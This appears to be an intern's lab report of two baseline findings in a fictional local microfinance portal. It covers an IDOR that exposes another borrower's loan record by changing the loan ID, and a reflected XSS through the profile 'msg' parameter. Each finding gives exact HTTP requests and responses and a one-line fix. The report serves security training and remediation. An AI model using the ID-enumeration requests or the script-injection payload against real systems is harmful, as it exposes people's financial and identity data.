# Task 2 – Baseline Vulnerability Findings (XSS & IDOR)

**Intern:** Amaan Jahangir  
**Organisation:** Ezitech Software House  
**Project:** Secure Refactor and Retest of a Sample Lending Portal (XSS and IDOR)  
**Scope:** Local lab instance only (`http://127.0.0.1:5000`) using generated sample data.

> **Ranking Basis:** Findings below are ordered by **what an attacker gains** on the application rather than a scanner score.

---

## Finding 1 (Rank #1 by Attacker Gain): Broken Object Level Authorization / IDOR on Loan Records (`/loans/<int:loan_id>`)

### What an Attacker Gains
From a single low-privilege borrower session (`borrower1`), an attacker can enumerate loan IDs (`/loans/101`, `/loans/102`, and other seeded IDs) and directly read other borrowers' loan details, balances, repayment histories, sample national IDs, and sample bank accounts without needing victim interaction.

### Exact Requests (Single `borrower1` Session)

**Request A — Own Loan (`#101`):**
```http
GET /loans/101 HTTP/1.1
Host: 127.0.0.1:5000
Cookie: session=<YOUR_BORROWER1_SESSION_COOKIE>
User-Agent: curl/8.x
Accept: */*
```

**Request B — Another Borrower's Loan (`#102`):**
```http
GET /loans/102 HTTP/1.1
Host: 127.0.0.1:5000
Cookie: session=<YOUR_BORROWER1_SESSION_COOKIE>
User-Agent: curl/8.x
Accept: */*
```

### Exact Responses
**Response A (`GET /loans/101` — `borrower1`):**
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.14.0
Date: Thu, 10 Dec 2026 11:39:35 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1966
Vary: Cookie
Connection: close

<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Microfinance Borrower Portal (Lab Baseline)</title>
  <style>
    body { font-family: Arial, sans-serif; margin: 32px; max-width: 920px; }
    .banner { background: #fff3cd; border: 1px solid #ffe69c; padding: 10px 14px; margin-bottom: 18px; }
    .nav { margin-bottom: 20px; padding-bottom: 10px; border-bottom: 1px solid #ddd; }
    .nav a { margin-right: 14px; }
    table { border-collapse: collapse; width: 100%; margin-top: 12px; }
    th, td { border: 1px solid #ccc; padding: 8px 10px; text-align: left; }
    th { background: #f4f4f4; }
    .error { color: #b00020; font-weight: bold; }
    .box { background: #f9f9f9; border: 1px solid #ddd; padding: 14px; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="banner">
    <strong>Local Lab Only:</strong> Fictional microfinance borrower portal using generated sample data.
  </div>
  
    <div class="nav">
      <span>Signed in as <strong>borrower1</strong> (borrower)</span> |
      <a href="/profile">Profile</a>
      <a href="/loans/101">Sample Loan (#101)</a>
      <a href="/admin">Admin Borrower List</a>
      <a href="/logout">Logout</a>
    </div>
  
  
      <h2>Loan Details ΓÇö Loan #101</h2>
      <table>
        <tr><th>Loan ID</th><td>101</td></tr>
        <tr><th>Borrower Username</th><td>borrower1</td></tr>
        <tr><th>Borrower Name</th><td>Tariq Mahmood (Sample)</td></tr>
        <tr><th>National ID (Sample)</th><td>99101-1000001-1</td></tr>
        <tr><th>Bank Account (Sample)</th><td>PK00-LAB0-100000000001</td></tr>
        <tr><th>Loan Type</th><td>Micro-Enterprise Working Capital</td></tr>
        <tr><th>Principal (USD)</th><td>$2500</td></tr>
        <tr><th>Remaining Balance (USD)</th><td>$1400</td></tr>
        <tr><th>Status</th><td>Active</td></tr>
        <tr><th>Repayment History</th><td>6 of 12 monthly installments paid on time</td></tr>
      </table>
    
</body>
</html>

```

**Response B (`GET /loans/102` — `borrower2` accessed from `borrower1` session):**
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.14.0
Date: Thu, 10 Dec 2026 11:39:43 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1950
Vary: Cookie
Connection: close

<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Microfinance Borrower Portal (Lab Baseline)</title>
  <style>
    body { font-family: Arial, sans-serif; margin: 32px; max-width: 920px; }
    .banner { background: #fff3cd; border: 1px solid #ffe69c; padding: 10px 14px; margin-bottom: 18px; }
    .nav { margin-bottom: 20px; padding-bottom: 10px; border-bottom: 1px solid #ddd; }
    .nav a { margin-right: 14px; }
    table { border-collapse: collapse; width: 100%; margin-top: 12px; }
    th, td { border: 1px solid #ccc; padding: 8px 10px; text-align: left; }
    th { background: #f4f4f4; }
    .error { color: #b00020; font-weight: bold; }
    .box { background: #f9f9f9; border: 1px solid #ddd; padding: 14px; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="banner">
    <strong>Local Lab Only:</strong> Fictional microfinance borrower portal using generated sample data.
  </div>
  
    <div class="nav">
      <span>Signed in as <strong>borrower1</strong> (borrower)</span> |
      <a href="/profile">Profile</a>
      <a href="/loans/101">Sample Loan (#101)</a>
      <a href="/admin">Admin Borrower List</a>
      <a href="/logout">Logout</a>
    </div>
  
  
      <h2>Loan Details - Loan #102</h2>
      <table>
        <tr><th>Loan ID</th><td>102</td></tr>
        <tr><th>Borrower Username</th><td>borrower2</td></tr>
        <tr><th>Borrower Name</th><td>Sadia Tariq (Sample)</td></tr>
        <tr><th>National ID (Sample)</th><td>99101-1000002-2</td></tr>
        <tr><th>Bank Account (Sample)</th><td>PK00-LAB0-100000000002</td></tr>
        <tr><th>Loan Type</th><td>Sewing Machine Upgrade Loan</td></tr>
        <tr><th>Principal (USD)</th><td>$1200</td></tr>
        <tr><th>Remaining Balance (USD)</th><td>$600</td></tr>
        <tr><th>Status</th><td>Active</td></tr>
        <tr><th>Repayment History</th><td>5 of 10 installments paid on time</td></tr>
      </table>
    
</body>
</html>

```

### One-Line Fix Suggestion
Enforce ownership and role checks on `/loans/<int:loan_id>` so non-admin users can only view loans where `loans.borrower_id == session["user_id"]`, returning `403 Forbidden` otherwise.

---

## Finding 2 (Rank #2 by Attacker Gain): Reflected Cross-Site Scripting (XSS) on Profile Notice (`/profile?msg=`)

### What an Attacker Gains
If an authenticated user visits a crafted URL containing a payload in the `msg` query parameter, arbitrary JavaScript executes inside their browser session in the origin of `http://127.0.0.1:5000`, allowing page manipulation, UI spoofing, or reading/acting on data accessible to that session (subject to cookie flags such as `HttpOnly`).

### Exact Request
```http
GET /profile?msg=%3Cscript%3Ealert%28%27xss-lab%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:5000
Cookie: session=<YOUR_BORROWER1_SESSION_COOKIE>
User-Agent: curl/8.x
Accept: */*
```

### Exact Response
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.14.0
Date: Thu, 10 Dec 2026 11:36:50 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1955
Vary: Cookie
Connection: close

<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Microfinance Borrower Portal (Lab Baseline)</title>
  <style>
    body { font-family: Arial, sans-serif; margin: 32px; max-width: 920px; }
    .banner { background: #fff3cd; border: 1px solid #ffe69c; padding: 10px 14px; margin-bottom: 18px; }
    .nav { margin-bottom: 20px; padding-bottom: 10px; border-bottom: 1px solid #ddd; }
    .nav a { margin-right: 14px; }
    table { border-collapse: collapse; width: 100%; margin-top: 12px; }
    th, td { border: 1px solid #ccc; padding: 8px 10px; text-align: left; }
    th { background: #f4f4f4; }
    .error { color: #b00020; font-weight: bold; }
    .box { background: #f9f9f9; border: 1px solid #ddd; padding: 14px; margin-top: 12px; }
  </style>
</head>
<body>
  <div class="banner">
    <strong>Local Lab Only:</strong> Fictional microfinance borrower portal using generated sample data.
  </div>
  
    <div class="nav">
      <span>Signed in as <strong>borrower1</strong> (borrower)</span> |
      <a href="/profile">Profile</a>
      <a href="/loans/101">Sample Loan (#101)</a>
      <a href="/admin">Admin Borrower List</a>
      <a href="/logout">Logout</a>
    </div>
  
  
      <h2>Borrower Profile</h2>
      <div class='box'><strong>Notice:</strong> <script>alert('xss-lab')</script></div>
      <table>
        <tr><th>Username</th><td>borrower1</td></tr>
        <tr><th>Full Name</th><td>Tariq Mahmood (Sample)</td></tr>
        <tr><th>Role</th><td>borrower</td></tr>
        <tr><th>National ID (Sample)</th><td>99101-1000001-1</td></tr>
        <tr><th>Bank Account (Sample)</th><td>PK00-LAB0-100000000001</td></tr>
        <tr><th>Loan Record</th><td><a href="/loans/101">View Loan #101 (Micro-Enterprise Working Capital)</a></td></tr>
      </table>
      <p style="margin-top:14px;">Tip: Try opening another loan ID directly such as <code>/loans/102</code> or <code>/loans/103</code>.</p>
    
</body>
</html>

```

### One-Line Fix Suggestion
HTML-escape or safely render `msg` using Jinja auto-escaping (or a strict allowlist) instead of interpolating `raw_msg` directly into raw HTML.